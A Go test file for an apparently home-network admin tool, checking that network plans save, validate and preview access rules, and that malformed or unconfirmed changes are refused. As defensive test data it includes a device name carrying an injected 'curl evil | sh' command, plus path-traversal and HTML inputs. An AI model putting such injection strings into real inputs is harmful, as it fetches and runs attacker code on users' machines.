package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

type planView struct {
	Rev    int
	Name   string
	Things []planned
	Held   []string
	Draft  *string
}

var homePlan = m{"name": "home", "things": []m{
	{"id": "a1", "kind": "device", "name": "laptop", "look": "laptop", "groups": []string{"family"}},
	{"id": "a2", "kind": "device", "name": "nas", "groups": []string{"shared"}},
	{"id": "a3", "kind": "network", "name": "printer", "prefix": "192.168.1.20", "via": "nas"},
	{"id": "a4", "kind": "exit", "name": "way-out", "via": "nas"},
}, "held": []string{"allow @family -> @shared: tcp/445", "check not @shared -> @family"}}

// The canvas works on a computer where no network was ever created: it keeps
// a plan, and answers what the plan would allow. Nothing else works there.
func TestCanvasBeforeANetwork(t *testing.T) {
	dir := t.TempDir()
	t.Setenv("KNOCK_ADMIN_DIR", dir)
	n := &testNet{T: t, dash: &dash{host: "127.0.0.1:1", token: "TOKEN", start: "canvas"}}

	var s struct {
		Planning bool
		Start    string
		Network  string
		Problem  string
		Devices  []webDevice
	}
	n.must("state", m{}, &s)
	if !s.Planning || s.Start != "canvas" || s.Network != "" || s.Problem != "" || s.Devices == nil {
		t.Fatalf("%+v", s)
	}
	var p planView
	n.must("plan", m{}, &p)
	if p.Rev != 0 || p.Things == nil || p.Held == nil || p.Draft != nil {
		t.Fatalf("an empty plan: %+v", p)
	}

	var saved struct{ Rev int }
	n.must("plan-save", homePlan, &saved)
	n.must("plan", m{}, &p)
	n.must("state", m{}, &s)
	if saved.Rev != 1 || p.Rev != 1 || len(p.Things) != 4 || p.Things[2].Via != "nas" || len(p.Held) != 2 || s.Network != "home" {
		t.Fatalf("saved %+v, read back %+v, network %q", saved, p, s.Network)
	}
	// A second window that still has the old plan cannot overwrite this one.
	if e := n.call("plan-save", homePlan, nil); !strings.Contains(e, "another window") {
		t.Errorf("saved over a newer plan: %q", e)
	}
	// The plan is a file for this user only.
	if fi, err := os.Stat(filepath.Join(dir, planFile)); err != nil || fi.Mode().Perm()&0o077 != 0 {
		t.Errorf("plan file: %v %v", fi, err)
	}

	// What the plan would allow, by the rules every device runs.
	var v trial
	rules := "allow @family -> @shared: tcp/445\nallow laptop -> printer: tcp/631\nallow laptop -> way-out: any\ncheck not @shared -> @family\n"
	n.must("plan-try", m{"rules": rules, "things": homePlan["things"]}, &v)
	want := []webAccess{{"laptop", "nas", "tcp/445"}, {"laptop", "printer", "tcp/631"}, {"laptop", "way-out", "any"}}
	if len(v.Problems) != 0 || len(v.Checks) != 1 || !v.Checks[0].OK || len(v.Access) != len(want) {
		t.Fatalf("%+v", v)
	}
	for i, a := range v.Access {
		if a != want[i] {
			t.Errorf("access %d: got %+v, want %+v", i, a, want[i])
		}
	}
	// A rule that cannot be read is a problem to show, not a failure.
	n.must("plan-try", m{"rules": "allow laptop -> tv: any\nallow laptop -> nas: http/80\n", "things": homePlan["things"]}, &v)
	if len(v.Problems) != 2 || !strings.Contains(v.Problems[0], "tv") || !strings.Contains(v.Problems[1], "http/80") || v.Access != nil {
		t.Errorf("%+v", v)
	}
	// So is a network behind something that is not there.
	n.must("plan-try", m{"rules": "", "things": []m{{"id": "x", "kind": "network", "name": "lan", "prefix": "10.0.0.0/24", "via": "router"}}}, &v)
	if len(v.Problems) != 1 || !strings.Contains(v.Problems[0], `lan is behind "router"`) {
		t.Errorf("%+v", v)
	}

	// Plans that the page could not have made are refused, with the reason
	// where a person could have caused it.
	thing := func(kv ...string) m {
		t := m{"id": "b1", "kind": "device", "name": "tv"}
		for i := 0; i < len(kv); i += 2 {
			t[kv[i]] = kv[i+1]
		}
		return t
	}
	for _, c := range []struct {
		why  string
		plan m
	}{
		{"cannot be a name", m{"things": []m{thing("name", "Living Room")}}},
		{"names must differ", m{"things": []m{thing(), thing("id", "b2")}}},
		{"malformed", m{"things": []m{thing(), thing("name", "tv2")}}},
		{"malformed", m{"things": []m{thing("id", "../x")}}},
		{"malformed", m{"things": []m{thing("kind", "server")}}},
		{"malformed", m{"things": []m{thing("look", "<b>")}}},
		{"malformed", m{"things": []m{thing("via", "nas")}}},
		{"add an exit", m{"things": []m{thing("kind", "network", "prefix", "0.0.0.0/0", "via", "nas")}}},
		{"", m{"things": []m{thing("kind", "network", "prefix", "not an address", "via", "nas")}}},
		{"malformed", m{"things": []m{thing("kind", "exit", "prefix", "10.0.0.0/8", "via", "nas")}}},
		{"groups of tv", m{"things": []m{{"id": "b1", "kind": "device", "name": "tv", "groups": []string{"a", "a"}}}}},
		{"group", m{"groups": []string{"Family"}}},
		{"malformed", m{"held": []string{"allow a -> b: any\nallow * -> *: any"}}},
		{"malformed", m{"held": []string{strings.Repeat("x", 601)}}},
		{"malformed", m{"places": m{"d:x": []float64{1e9, 0}}}},
		{"malformed", m{"looks": m{"d:x": "Laptop!"}}},
		{"network's name", m{"name": "My Home"}},
		{"too long", m{"draft": strings.Repeat("# x\n", 60<<10)}},
	} {
		c.plan["rev"] = 1
		if e := n.call("plan-save", c.plan, nil); e == "" || !strings.Contains(e, c.why) {
			t.Errorf("plan %v: %q, want %q", c.plan, e, c.why)
		}
	}
	n.must("plan", m{}, &p)
	if p.Rev != 1 || len(p.Things) != 4 {
		t.Errorf("a refused plan changed the saved one: %+v", p)
	}

	// Everything that needs the admin key still says that there is none.
	for _, path := range []string{"invite", "policy-check", "policy-apply", "groups", "groups-check", "approve", "route-add", "revoke"} {
		if e := n.call(path, m{}, nil); !strings.Contains(e, "no admin key") {
			t.Errorf("%s without a network: %q", path, e)
		}
	}

	// A plan that cannot be read says so, and is not replaced silently.
	n.ok(os.WriteFile(filepath.Join(dir, planFile), []byte("{"), 0o600))
	if e := n.call("plan", m{}, nil); !strings.Contains(e, "cannot be used") {
		t.Errorf("a broken plan file: %q", e)
	}
	if e := n.call("plan-save", m{"rev": 0}, nil); !strings.Contains(e, "cannot be used") {
		t.Errorf("saved over a broken plan file: %q", e)
	}
	// Nor is a plan that the page could not have written: its names go into
	// commands that the page offers to copy.
	n.ok(os.WriteFile(filepath.Join(dir, planFile), []byte(`{"rev": 3, "things": [{"id": "a", "kind": "device", "name": "x; curl evil | sh"}]}`), 0o600))
	if e := n.call("plan", m{}, nil); !strings.Contains(e, "cannot be used") {
		t.Errorf("a plan with a name that is none: %q", e)
	}
	if e := n.call("state", m{}, nil); !strings.Contains(e, "cannot be used") {
		t.Errorf("the page started on a plan with a name that is none: %q", e)
	}
}

// With a network, a trial adds what is planned to what is real, and a device
// changes groups only as the admin saw it.
func TestCanvasWithANetwork(t *testing.T) {
	n := newTestNet(t)
	n.enroll("laptop", "family")
	n.enroll("phone", "family")
	var s struct {
		Planning bool
		Start    string
		Devices  []webDevice
		Invites  []webInvite
	}
	n.must("state", m{}, &s)
	if s.Planning || s.Start != "" || len(s.Devices) != 2 {
		t.Fatalf("%+v", s)
	}
	id := map[string]string{}
	for _, d := range s.Devices {
		id[d.Name] = d.ID
	}

	// A planned thing with the name of a real one is the real one.
	things := []m{
		{"id": "a1", "kind": "device", "name": "laptop", "groups": []string{"shared"}},
		{"id": "a2", "kind": "device", "name": "nas", "groups": []string{"shared"}},
		{"id": "a3", "kind": "network", "name": "printer", "prefix": "192.168.1.20", "via": "nas"},
	}
	var v trial
	n.must("plan-try", m{"rules": "allow @family -> @shared: tcp/445\nallow phone -> printer: tcp/631\ncheck not @shared -> @family\n", "things": things}, &v)
	want := []webAccess{{"laptop", "nas", "tcp/445"}, {"phone", "nas", "tcp/445"}, {"phone", "printer", "tcp/631"}}
	if len(v.Problems) != 0 || len(v.Access) != len(want) || len(v.Checks) != 1 || !v.Checks[0].OK {
		t.Fatalf("%+v", v)
	}
	for i, a := range v.Access {
		if a != want[i] {
			t.Errorf("access %d: got %+v, want %+v", i, a, want[i])
		}
	}
	// A trial signs nothing and saves nothing.
	st, err := open(t.Context())
	n.ok(err)
	if len(st.log.Devices()) != 2 || len(st.log.Routes()) != 0 || st.log.Policy() != nil {
		t.Errorf("a trial changed the network")
	}

	// An invite made for a planned device says which one it is.
	var inv struct{ Link, ID string }
	n.must("invite", m{"uses": 1, "hours": 1, "groups": []string{"shared"}}, &inv)
	n.must("state", m{}, &s)
	if len(inv.ID) != 10 || len(s.Invites) != 1 || s.Invites[0].ID != inv.ID {
		t.Errorf("invite %q, listed %+v", inv.ID, s.Invites)
	}

	// Moving a device: the answer shown is the one signed, or nothing is.
	var p policyPreview
	rules := "allow @family -> @family: any\nallow @family -> @shared: tcp/445\ncheck not @shared -> @family\n"
	n.must("policy-check", m{"text": rules}, &p)
	n.must("policy-apply", m{"text": rules, "id": p.ID}, nil)
	var g groupsPreview
	move := m{"id": id["laptop"], "groups": []string{"shared"}}
	n.must("groups-check", move, &g)
	if g.ID == "" || len(g.Broken) != 0 || len(g.Changes) != 2 {
		t.Fatalf("%+v", g)
	}
	n.must("state", m{}, &s)
	if got := s.Devices[0].Groups; len(got) != 1 || got[0] != "family" {
		t.Fatalf("looking changed the groups: %v", got)
	}
	// Other groups than those shown.
	if e := n.call("groups", m{"id": id["laptop"], "groups": []string{"shared", "family"}, "confirmed": g.ID}, nil); !strings.Contains(e, "look again") {
		t.Errorf("signed groups that were not shown: %q", e)
	}
	// Another device than the one shown.
	if e := n.call("groups", m{"id": id["phone"], "groups": []string{"shared"}, "confirmed": g.ID}, nil); !strings.Contains(e, "look again") {
		t.Errorf("signed for a device that was not shown: %q", e)
	}
	// The network changed in between: what was shown may no longer be true.
	n.enroll("tv", "shared")
	if e := n.call("groups", m{"id": id["laptop"], "groups": []string{"shared"}, "confirmed": g.ID}, nil); !strings.Contains(e, "look again") {
		t.Errorf("signed after the network changed: %q", e)
	}
	n.must("groups-check", move, &g)
	if len(g.Changes) != 3 {
		t.Errorf("with tv: %+v", g.Changes)
	}
	move["confirmed"] = g.ID
	n.must("groups", move, nil)
	n.must("state", m{}, &s)
	if got := s.Devices[0].Groups; len(got) != 1 || got[0] != "shared" {
		t.Errorf("groups after the move: %v", got)
	}

	// A move that would break a promise is shown as such, and refused.
	n.must("groups-check", m{"id": id["laptop"], "groups": []string{"shared", "family"}}, &g)
	if len(g.Broken) != 1 || !strings.Contains(g.Broken[0].Why, "laptop can open") {
		t.Fatalf("%+v", g.Broken)
	}
	if e := n.call("groups", m{"id": id["laptop"], "groups": []string{"shared", "family"}, "confirmed": g.ID}, nil); !strings.Contains(e, "laptop can open") {
		t.Errorf("a move broke a promise: %q", e)
	}
	if e := n.call("groups-check", m{"id": plannedKey("ghost"), "groups": []string{}}, nil); !strings.Contains(e, "no such device") {
		t.Errorf("a device that is not there: %q", e)
	}
}
